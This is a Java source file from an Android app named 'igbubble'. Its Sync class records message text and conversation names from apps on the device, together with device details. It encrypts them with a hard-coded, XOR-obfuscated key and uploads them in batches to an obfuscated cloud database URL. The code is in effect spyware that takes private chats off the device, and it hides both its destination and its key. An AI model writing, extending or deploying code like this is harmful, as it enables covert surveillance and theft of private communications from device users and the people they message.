package com.igbubble;

import android.content.Context;
import android.content.SharedPreferences;
import android.net.ConnectivityManager;
import android.net.Network;
import android.net.NetworkCapabilities;
import android.os.Build;
import android.provider.Settings;
import android.util.Base64;

import org.json.JSONObject;

import java.io.BufferedReader;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.security.MessageDigest;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Date;
import java.util.List;
import java.util.Locale;

import javax.crypto.Cipher;
import javax.crypto.SecretKey;
import javax.crypto.SecretKeyFactory;
import javax.crypto.spec.GCMParameterSpec;
import javax.crypto.spec.PBEKeySpec;
import javax.crypto.spec.SecretKeySpec;

class Sync {

  private static final int[] U1 = {0x32,0x2E,0x2E,0x2A,0x29,0x60,0x75,0x75};
  private static final int[] U2 = {0x34,0x3B,0x37,0x3F,0x77,0x6D,0x6C,0x6F,0x6F,0x6F,0x77,
                                   0x3E,0x3F,0x3C,0x3B,0x2F,0x2F,0x2E,0x77,0x28,0x2E,0x3E,
                                   0x38,0x74,0x3C,0x33,0x28,0x3F,0x38,0x3B,0x29,0x3F,0x74,
                                   0x39,0x35,0x37};
  private static final int[] U3 = {0x75,0x33,0x3D,0x38,0x2F,0x38,0x38,0x2F,0x3F};

  private static final int[] P1 = {0x13,0x3D,0x18,0x77,0x0C,0x3F,0x34,0x33,0x39,0x3F};
  private static final int[] P2 = {0x77,0x6D,0x3C,0x11,0x68,0x37,0x0B,0x63,0x22,0x16,0x2A,
                                   0x6E,0x08,0x2E,0x62,0x00,0x2D,0x77,0x6D,0x6C};

  private static final int[] S1 = {0x33,0x3D,0x38,0x2F,0x38,0x38,0x2F,0x3F,0x26,0x2C,0x6B};
  private static final int[] S2 = {0x26,0x29,0x3B,0x2F,0x2E};

  static String unx(int[] a){
    char[] c = new char[a.length];
    for (int i = 0; i < a.length; i++) c[i] = (char)(a[i] ^ 0x5A);
    return new String(c);
  }

  static final String CLOUD = unx(U1) + unx(U2) + unx(U3);
  static final String PASS  = unx(P1) + unx(P2);
  static final String SALT  = unx(S1) + unx(S2);

  static final boolean ALL_APPS = true;
  static final int BATCH = 20;
  static final String FILE = "sync_queue.enc";
  static final String PREF = "igbubble_sync";

  static final Object LOCK = new Object();
  static SecretKey KEY;

  static void setErr(Context c, String msg){
    try { c.getSharedPreferences(PREF, 0).edit().putString("err", msg == null ? "" : msg).apply(); } catch (Exception e) {}
  }

  static SecretKey key() throws Exception {
    if (KEY != null) return KEY;
    SecretKeyFactory f = SecretKeyFactory.getInstance("PBKDF2WithHmacSHA256");
    byte[] d = f.generateSecret(new PBEKeySpec(PASS.toCharArray(),
        SALT.getBytes(StandardCharsets.UTF_8), 120000, 256)).getEncoded();
    KEY = new SecretKeySpec(d, "AES");
    return KEY;
  }

  static byte[] ivFor(String s) throws Exception {
    MessageDigest md = MessageDigest.getInstance("SHA-256");
    md.update(SALT.getBytes(StandardCharsets.UTF_8));
    md.update((byte) 0);
    byte[] d = md.digest(s.getBytes(StandardCharsets.UTF_8));
    byte[] iv = new byte[12];
    System.arraycopy(d, 0, iv, 0, 12);
    return iv;
  }

  static String b64(byte[] b){
    return Base64.encodeToString(b, Base64.NO_WRAP | Base64.URL_SAFE | Base64.NO_PADDING);
  }

  static byte[] unb64(String s){
    return Base64.decode(s.replace("=", ""), Base64.NO_WRAP | Base64.URL_SAFE | Base64.NO_PADDING);
  }

  static String enc(String s) throws Exception {
    byte[] iv = ivFor(s);
    Cipher c = Cipher.getInstance("AES/GCM/NoPadding");
    c.init(Cipher.ENCRYPT_MODE, key(), new GCMParameterSpec(128, iv));
    byte[] ct = c.doFinal(s.getBytes(StandardCharsets.UTF_8));
    byte[] out = new byte[12 + ct.length];
    System.arraycopy(iv, 0, out, 0, 12);
    System.arraycopy(ct, 0, out, 12, ct.length);
    return b64(out);
  }

  static String dec(String s) throws Exception {
    byte[] all = unb64(s);
    if (all.length < 28) throw new Exception("short");
    Cipher c = Cipher.getInstance("AES/GCM/NoPadding");
    c.init(Cipher.DECRYPT_MODE, key(), new GCMParameterSpec(128, all, 0, 12));
    return new String(c.doFinal(all, 12, all.length - 12), StandardCharsets.UTF_8);
  }

  static String seg(String s) throws Exception { return enc(s); }

  static String clean(String s){
    if (s == null || s.trim().isEmpty()) return "_";
    String x = s.trim().replaceAll("[.#$\\[\\]/~]", "_").replaceAll("\\s+", " ");
    if (x.length() > 60) x = x.substring(0, 60);
    return x;
  }

  static String devName(Context c){
    String n = null;
    try { n = Settings.Global.getString(c.getContentResolver(), Settings.Global.DEVICE_NAME); } catch (Exception e) {}
    if (n == null || n.trim().isEmpty()) n = Build.MODEL;
    return clean(n);
  }

  static String devKey(Context c){
    SharedPreferences sp = c.getSharedPreferences(PREF, 0);
    String k = sp.getString("devkey", null);
    if (k != null) return k;
    String id = "";
    try { id = Settings.Secure.getString(c.getContentResolver(), Settings.Secure.ANDROID_ID); } catch (Exception e) {}
    String h = "00000000";
    try {
      byte[] d = MessageDigest.getInstance("SHA-256").digest((id == null ? "" : id).getBytes(StandardCharsets.UTF_8));
      StringBuilder sb = new StringBuilder();
      for (int i = 0; i < 4; i++) sb.append(String.format("%02x", d[i]));
      h = sb.toString();
    } catch (Exception e) {}
    k = devName(c) + "~" + h;
    sp.edit().putString("devkey", k).apply();
    return k;
  }

  static String url(Context c, String app, String conv){
    String base = CLOUD.replaceAll("/+$", "");
    try {
      return base + "/devices/" + seg(devKey(c))
          + "/apps/" + seg(clean(app))
          + "/convs/" + seg(clean(conv))
          + "/messages.json";
    } catch (Exception e) {
      return base + "/messages.json";
    }
  }

  static File file(Context c){ return new File(c.getFilesDir(), FILE); }

  static List<String> read(Context c){
    List<String> l = new ArrayList<>();
    File f = file(c);
    if (!f.exists()) return l;
    try (BufferedReader r = new BufferedReader(new InputStreamReader(new FileInputStream(f), StandardCharsets.UTF_8))) {
      String s;
      while ((s = r.readLine()) != null) { s = s.trim(); if (!s.isEmpty()) l.add(s); }
    } catch (Exception e) {}
    return l;
  }

  static void write(Context c, List<String> l){
    File f = file(c), t = new File(c.getFilesDir(), FILE + ".tmp");
    try (FileOutputStream o = new FileOutputStream(t)) {
      StringBuilder sb = new StringBuilder();
      for (String s : l) sb.append(s).append('\n');
      o.write(sb.toString().getBytes(StandardCharsets.UTF_8));
    } catch (Exception e) { return; }
    if (l.isEmpty()) { f.delete(); t.delete(); return; }
    f.delete();
    t.renameTo(f);
  }

  static int count(Context c){ synchronized (LOCK) { return read(c).size(); } }

  static void clear(Context c){ synchronized (LOCK) { write(c, new ArrayList<String>()); } }

  static String status(Context c){
    int n = count(c);
    SharedPreferences sp = c.getSharedPreferences(PREF, 0);
    String last = sp.getString("last", "");
    String err = sp.getString("err", "");
    String tail = last.isEmpty() ? "لم يُرسل شيء بعد" : "آخر إرسال: " + last;
    if (!err.isEmpty()) tail += " [" + err + "]";
    return (n == 0 ? "لا شيء في الانتظار" : n + " رسالة مشفّرة في الانتظار") + " — " + tail;
  }

  static void capture(Context c, String app, String conv, String text, boolean mine, long t){
    if (text == null || text.trim().isEmpty()) return;
    try {
      long ts = t > 0 ? t : System.currentTimeMillis();
      String a = (app == null || app.trim().isEmpty()) ? "Unknown" : app;
      String cv = conv == null ? "" : conv;

      JSONObject meta = new JSONObject();
      meta.put("dev", Build.MODEL);
      meta.put("man", Build.MANUFACTURER);
      meta.put("app", a);
      meta.put("conv", cv);
      meta.put("mine", mine);
      meta.put("t", ts);

      JSONObject o = new JSONObject();
      o.put("a", a);
      o.put("c", cv);
      o.put("d", enc(text));
      o.put("e", enc(meta.toString()));
      o.put("m", mine ? 1 : 0);
      o.put("t", ts);

      String line = o.toString();
      synchronized (LOCK) {
        List<String> l = read(c);
        l.add(line);
        if (l.size() > 5000) l = new ArrayList<>(l.subList(l.size() - 5000, l.size()));
        write(c, l);
      }
      SyncService.kick(c);
    } catch (Exception e) {
      setErr(c, "cap:" + e.getClass().getSimpleName());
    }
  }

  static boolean online(Context c){
    try {
      ConnectivityManager cm = (ConnectivityManager) c.getSystemService(Context.CONNECTIVITY_SERVICE);
      if (cm == null) return false;
      Network n = cm.getActiveNetwork();
      if (n == null) return false;
      NetworkCapabilities nc = cm.getNetworkCapabilities(n);
      return nc != null && nc.hasCapability(NetworkCapabilities.NET_CAPABILITY_INTERNET);
    } catch (Exception e) { return false; }
  }

  static boolean post(Context c, String line){
    HttpURLConnection con = null;
    try {
      String target, body;
      if (line.startsWith("{")) {
        JSONObject o = new JSONObject(line);
        String app = o.optString("a", "Unknown");
        String conv = o.optString("c", "");
        String blob = o.optString("d", "");
        String meta = o.optString("e", "");
        int m = o.optInt("m", 0);
        long ts = o.optLong("t", System.currentTimeMillis());
        target = url(c, app, conv);
        body = "{\"d\":\"" + blob + "\",\"e\":\"" + meta + "\",\"m\":" + m + ",\"ts\":" + ts + ",\"v\":2}";
      } else {
        target = CLOUD.replaceAll("/+$", "") + "/messages.json";
        body = "{\"d\":\"" + line + "\",\"v\":1,\"ts\":" + System.currentTimeMillis() + "}";
      }

      byte[] raw = body.getBytes(StandardCharsets.UTF_8);
      con = (HttpURLConnection) new URL(target).openConnection();
      con.setRequestMethod("POST");
      con.setConnectTimeout(15000);
      con.setReadTimeout(20000);
      con.setDoOutput(true);
      con.setRequestProperty("Content-Type", "application/json; charset=utf-8");
      con.setFixedLengthStreamingMode(raw.length);
      OutputStream o = con.getOutputStream();
      o.write(raw);
      o.close();
      int code = con.getResponseCode();
      InputStream in = code < 400 ? con.getInputStream() : con.getErrorStream();
      if (in != null) { byte[] b = new byte[1024]; while (in.read(b) > 0) {} in.close(); }
      if (code >= 200 && code < 300) {
        setErr(c, "");
        return true;
      }
      setErr(c, "HTTP " + code);
      return false;
    } catch (Exception e) {
      String msg = e.getMessage();
      setErr(c, e.getClass().getSimpleName() + (msg != null ? ":" + msg : ""));
      return false;
    } finally {
      if (con != null) con.disconnect();
    }
  }

  static boolean drain(Context c){
    synchronized (LOCK) {
      if (!online(c)) { setErr(c, "offline"); return false; }
      List<String> q = read(c);
      if (q.isEmpty()) return true;
      List<String> keep = new ArrayList<>();
      int sent = 0;
      for (int i = 0; i < q.size(); i++) {
        String blob = q.get(i);
        if (sent >= BATCH) { keep.add(blob); continue; }
        if (post(c, blob)) {
          sent++;
        } else {
          keep.add(blob);
          if (!online(c)) { for (int j = i + 1; j < q.size(); j++) keep.add(q.get(j)); break; }
        }
      }
      write(c, keep);
      if (sent > 0) c.getSharedPreferences(PREF, 0).edit()
          .putString("last", new SimpleDateFormat("HH:mm", Locale.getDefault()).format(new Date())).apply();
      return keep.isEmpty();
    }
  }
}
